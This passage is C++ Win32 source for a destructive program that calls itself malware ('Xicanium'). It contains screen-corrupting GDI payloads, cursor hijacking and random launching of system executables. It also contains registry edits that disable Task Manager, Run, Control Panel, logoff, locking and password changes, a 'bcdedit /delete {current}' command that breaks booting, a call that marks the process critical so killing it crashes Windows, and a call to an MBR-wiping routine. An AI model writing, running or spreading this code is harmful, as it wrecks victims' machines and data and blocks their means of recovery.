    RGBQUAD* rgbquad = NULL;
    HSL hslcolor;

    bmp = CreateDIBSection(hdc, &bmpi, DIB_RGB_COLORS, (void**)&rgbquad, NULL, 0);
    SelectObject(hdcCopy, bmp);

    INT i = 0;

    while (1)
    {
        hdc = GetDC(NULL);
        for (int m = 0; m < 15; m++) {
            int rx = rand() % w;
            BitBlt(hdc, rx, 10, 30, h, hdc, rx, 0, SRCAND);
        }
        StretchBlt(hdcCopy, 0, 0, w, h, hdc, 0, 0, w, h, SRCCOPY);

        RGBQUAD rgbquadCopy;

        for (int x = 0; x < w; x++)
        {
            for (int y = 0; y < h; y++)
            {
                int index = y * w + x;

                FLOAT fx = (x - i) ^ (y - i);

                rgbquadCopy = rgbquad[index];

                hslcolor = Colors::rgb2hsl(rgbquadCopy);
                hslcolor.h = fmod(fx / 300.f + y / h * .1f, 1.f);

                rgbquad[index] = Colors::hsl2rgb(hslcolor);
            }
        }

        i++;
        StretchBlt(hdc, 0, 0, w, h, hdcCopy, 0, 0, w, h, SRCCOPY);
        ReleaseDC(NULL, hdc); DeleteDC(hdc);
    }

    return 0x00;
}
DWORD WINAPI Payload4(LPVOID lpParam) {
    int w = GetSystemMetrics(0), h = GetSystemMetrics(1);
    int signX = 1;
    int signY = 1;
    int incrementor = 10;
    int x = 10;
    int y = 10;
    LPCSTR text = "xicanium";
    COLORREF rainbow[] = {
        Colors::Red,
        Colors::Orange,
        Colors::Yellow,
        Colors::Green,
        Colors::Cyan,
        Colors::Blue,
        Colors::Purple
    };
    int colorIndex = 0;
    for (;;) {
        HDC hdc = GetDC(0);
        HFONT font = CreateFontA(70, 0, 0, 0, FW_BOLD, FALSE, FALSE, FALSE, ANSI_CHARSET, OUT_DEFAULT_PRECIS, CLIP_DEFAULT_PRECIS, DEFAULT_QUALITY, DEFAULT_PITCH | FF_DONTCARE, "Baby Kruffy");
        SelectObject(hdc, font);
        SetBkMode(hdc, TRANSPARENT);
        SetTextColor(hdc, rainbow[colorIndex]);
        SIZE textSize;
        GetTextExtentPoint32A(hdc, text, lstrlenA(text), &textSize);
        TextOutA(hdc, x, y, text, lstrlenA(text));
        x += incrementor * signX;
        y += incrementor * signY;
        if (y >= h - textSize.cy) {
            signY = -1;
        }
        if (x >= w - textSize.cx) {
            signX = -1;
        }
        if (y <= 0) {
            signY = 1;
        }
        if (x <= 0) {
            signX = 1;
        }
        colorIndex = (colorIndex + 1) % 7;
        Sleep(10);
        DeleteObject(font);
        ReleaseDC(0, hdc);
    }
}
DWORD WINAPI Payload5(LPVOID lpParam) {
    int w = GetSystemMetrics(0), h = GetSystemMetrics(1);
    for (;;) {
        HDC hdc = GetDC(0);
        HBRUSH brush = CreateSolidBrush(RGB(rand() % 255, rand() % 255, rand() % 255));
        SelectObject(hdc, brush);
        PatBlt(hdc, 0, 0, w, h, PATINVERT);
        DeleteObject(brush);
        ReleaseDC(0, hdc);
        Sleep(10);
    }
}
DWORD WINAPI Payload6(LPVOID lpParam) {
    int w = GetSystemMetrics(0), h = GetSystemMetrics(1);
    for (;;) {
        HDC hdc = GetDC(0);
        HBRUSH brush = CreateSolidBrush(RGB(rand() % 255, rand() % 255, rand() % 255));
        SelectObject(hdc, brush);
        PatBlt(hdc, 0, 0, w, h, PATINVERT);
        DeleteObject(brush);
        ReleaseDC(0, hdc);
        Sleep(10);
    }
}
DWORD WINAPI Payload7(LPVOID lpParam) {
    int w = GetSystemMetrics(0), h = GetSystemMetrics(1);
    for (;;) {
        HDC hdc = GetDC(0);
        POINT pts[4];
        for (int i = 0; i < 4; i++) {
            pts[i].x = rand() % w;
            pts[i].y = rand() % h;
        }
        HPEN penOuter = CreatePen(PS_SOLID, 10, RGB(0, 0, 0));
        SelectObject(hdc, penOuter);
        PolyBezier(hdc, pts, 4);
        DeleteObject(penOuter);
        HPEN penInner = CreatePen(PS_SOLID, 8, RGB(rand() % 255, rand() % 255, rand() % 255));
        SelectObject(hdc, penInner);
        PolyBezier(hdc, pts, 4);
        DeleteObject(penInner);
        ReleaseDC(0, hdc);
        Sleep(10);
    }
}
DWORD WINAPI Payload8(LPVOID lpParam) {
    HDC hdcScreen = GetDC(0), hdcMem = CreateCompatibleDC(hdcScreen);
    INT w = GetSystemMetrics(0), h = GetSystemMetrics(1);
    BITMAPINFO bmi = { 0 };
    PRGBQUAD rgbScreen = { 0 };
    bmi.bmiHeader.biSize = sizeof(BITMAPINFO);
    bmi.bmiHeader.biBitCount = 32;
    bmi.bmiHeader.biPlanes = 1;
    bmi.bmiHeader.biWidth = w;
    bmi.bmiHeader.biHeight = h;
    HBITMAP hbmTemp = CreateDIBSection(hdcScreen, &bmi, NULL, (void**)&rgbScreen, NULL, NULL);
    SelectObject(hdcMem, hbmTemp);
    int offset = 0;
    for (;;) {
        hdcScreen = GetDC(0);
        BitBlt(hdcMem, 0, 0, w, h, hdcScreen, 0, 0, SRCCOPY);
        for (INT y = 0; y < h; y++) {
            for (INT x = 0; x < w; x++) {
                int idx = y * w + x;
                int xMagenta = (x + offset) % w;
                int xGreen = (x - offset + w) % w;
                int idxMagenta = y * w + xMagenta;
                int idxGreen = y * w + xGreen;
                rgbScreen[idx].r = rgbScreen[idxMagenta].r;
                rgbScreen[idx].b = rgbScreen[idxMagenta].b;
                rgbScreen[idx].g = rgbScreen[idxGreen].g;
            }
        }
        offset = (offset + 5) % w;
        BitBlt(hdcScreen, 0, 0, w, h, hdcMem, 0, 0, SRCCOPY);
        ReleaseDC(NULL, hdcScreen); DeleteDC(hdcScreen);
        Sleep(10);
    }
}
DWORD WINAPI Payload9(LPVOID lpParam) {
    int w = GetSystemMetrics(0), h = GetSystemMetrics(1);
    int signX = 1;
    int signY = 1;
    int incrementor = 10;
    int x = 10;
    int y = 10;
    for (;;) {
        HDC hdc = GetDC(0);
        PatBlt(hdc, x, y, 100, 100, PATINVERT);
        x += incrementor * signX;
        y += incrementor * signY;
        if (y >= h - 100) {
            signY = -1;
        }
        if (x >= w - 100) {
            signX = -1;
        }
        if (y <= 0) {
            signY = 1;
        }
        if (x <= 0) {
            signX = 1;
        }
        Sleep(10);
        ReleaseDC(0, hdc);
    }
}
DWORD WINAPI Payload10(LPVOID lpParam) {
    int w = GetSystemMetrics(0), h = GetSystemMetrics(1);
    LPCWSTR dlls[] = {
        L"user32.dll",
        L"shell32.dll",
        L"imageres.dll",
        L"moricons.dll"
    };
    for (;;) {
        HDC hdc = GetDC(0);
        LPCWSTR dll = dlls[rand() % 4];
        UINT count = ExtractIconExW(dll, -1, NULL, NULL, 0);
        if (count > 0) {
            HICON hIcon = NULL;
            ExtractIconExW(dll, rand() % count, &hIcon, NULL, 1);
            if (hIcon) {
                DrawIconEx(hdc, rand() % w, rand() % h, hIcon, 256, 256, 0, NULL, DI_NORMAL);
                DestroyIcon(hIcon);
            }
        }
        ReleaseDC(0, hdc);
        Sleep(10);
    }
}
DWORD WINAPI AudioThread(LPVOID lpParam) {
    Sound1();
    Sleep(300);
    Sound2();
    Sleep(300);
    Sound3();
    Sleep(300);
    Sound4();
    Sleep(300);
    Sound5();
    Sleep(300);
    Sound6();
    Sleep(300);
    Sound7();
    Sleep(300);
    Sound8();
    Sleep(300);
    Sound9();
    Sleep(300);
    Sound10();
    Sleep(300);
    Sound11();
    Sleep(300);
    Sound12();
    Sleep(300);
    Sound13();
    Sleep(300);
    Sound14();
    Sleep(300);
    Sound15();
    Sleep(300);
    Sound16();
    Sleep(300);
    Sound17();
    Sleep(300);
    Sound18();
    Sleep(300);
    Sound19();
    Sleep(300);
    Sound20();
    Sleep(300);
    Sound21();
    Sleep(300);
    Sound22();
    Sleep(300);
    Sound23();
    Sleep(300);
    Sound24();
    Sleep(300);
    Sound25();
    Sleep(300);
    ExitProcess(0);
    return 0;
}
DWORD WINAPI Cur(LPVOID lpParam) {
    int screenWidth = GetSystemMetrics(SM_CXSCREEN);
    int screenHeight = GetSystemMetrics(SM_CYSCREEN);
    srand(static_cast<unsigned int>(time(NULL)));

    while (true) {
        SetCursorPos(rand() % screenWidth, rand() % screenHeight);
        Sleep(1000);
    }
    return 0;
}
DWORD WINAPI opener(LPVOID lpvd)
{
    const char* defaultApps[] = {
        "calc", "notepad", "dxdiag", "write",
        "charmap", "taskmgr", "winver", "mspaint",
        "control", "mmc"
    };
    int totalDefault = sizeof(defaultApps) / sizeof(defaultApps[0]);

    while (1) {
        if (rand() % 3 != 0) {
            int idx = rand() % totalDefault;
            ShellExecuteA(NULL, NULL, defaultApps[idx], NULL, NULL, SW_SHOWDEFAULT);
        }
        else {
            WIN32_FIND_DATAA findData;
            HANDLE hFind = FindFirstFileA("C:\\Windows\\System32\\*.exe", &findData);

            if (hFind != INVALID_HANDLE_VALUE) {
                int targetIndex = rand() % 30;
                int currentIndex = 0;

                while (currentIndex < targetIndex && FindNextFileA(hFind, &findData)) {
                    if (!(findData.dwFileAttributes & FILE_ATTRIBUTE_DIRECTORY)) {
                        currentIndex++;
                    }
                }

                char fullPath[MAX_PATH];
                wsprintfA(fullPath, "C:\\Windows\\System32\\%s", findData.cFileName);
                ShellExecuteA(NULL, NULL, fullPath, NULL, NULL, SW_SHOWDEFAULT);
                FindClose(hFind);
            }
        }
        Sleep(rand() % 4000 + 1000);
    }
    return 0x00;
}
DWORD WINAPI Disabler(LPVOID lpParam) {
    system("taskkill /f /im taskmgr.exe");
    system("REG ADD hkcu\\Software\\Microsoft\\Windows\\CurrentVersion\\policies\\system /v DisableTaskMgr /t reg_dword /d 1 /f");
    system("REG ADD hkcu\\Software\\Microsoft\\Windows\\CurrentVersion\\policies\\Explorer /v NoRun /t reg_dword /d 1 /f");
    system("REG ADD hkcu\\Software\\Microsoft\\Windows\\CurrentVersion\\policies\\Explorer /v NoControlPanel /t reg_dword /d 1 /f");
    system("reg add HKLM\\Software\\Microsoft\\Windows\\CurrentVersion\\Policies\\System /v HideFastUserSwitching /t REG_DWORD /d 1 /f");
    system("reg add HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Policies\\Explorer /v NoLogoff /t REG_DWORD /d 1 /f");
    system("reg add HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Policies\\System /v DisableLockWorkstation /t REG_DWORD /d 1 /f");
    system("reg add HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Policies\\System /v DisableChangePassword /t REG_DWORD /d 1 /f");
    system("bcdedit /delete {current}");
    return 1;
}
int WINAPI WinMain(HINSTANCE a, HINSTANCE b, LPSTR c, int d) {
    if (MessageBoxW(NULL, L"Run malware?", L"Xicanium", MB_YESNO | MB_ICONWARNING) == IDNO) {
        return 0;
    }
    if (MessageBoxW(NULL, L"Are you sure? Not for epileptics!", L"Last warning!!!", MB_YESNO | MB_ICONWARNING) == IDNO) {
        return 0;
    }
    HMODULE hNtdll = GetModuleHandleA("ntdll.dll");
    if (hNtdll) {
        BOOLEAN bl; RAPdef rPriv = (RAPdef)GetProcAddress(hNtdll, "RtlAdjustPrivilege");
        RSPICdef fCrit = (RSPICdef)GetProcAddress(hNtdll, "RtlSetProcessIsCritical");
        if (rPriv != NULL && fCrit != NULL) { rPriv(20, TRUE, FALSE, &bl); fCrit(TRUE, NULL, FALSE); }
    }
    CreateThread(0, 0, MBRWiper, 0, 0, 0);
    CreateThread(0, 0, Disabler, 0, 0, 0);
    Sleep(5000);
    CreateThread(0, 0, opener, 0, 0, 0);
    CreateThread(0, 0, Cur, 0, 0, 0);

    srand((unsigned int)GetTickCount());

    LPTHREAD_START_ROUTINE payloads[] = {
        Payload1, Payload2, Payload3, Payload4, Payload5,
        Payload6, Payload7, Payload8, Payload9, Payload10
    };

    HANDLE hAudio = CreateThread(0, 0, AudioThread, 0, 0, 0);

    while (WaitForSingleObject(hAudio, 0) == WAIT_TIMEOUT) {
        int idx = rand() % 10;
        int duration = (5 + rand() % 11) * 1000;
        HANDLE hEffect = CreateThread(0, 0, payloads[idx], 0, 0, 0);
        Sleep(duration);
        TerminateThread(hEffect, 0);
        CloseHandle(hEffect);
        InvalidateRect(0, 0, 0);
    }

    CloseHandle(hAudio);
    return 0;
}
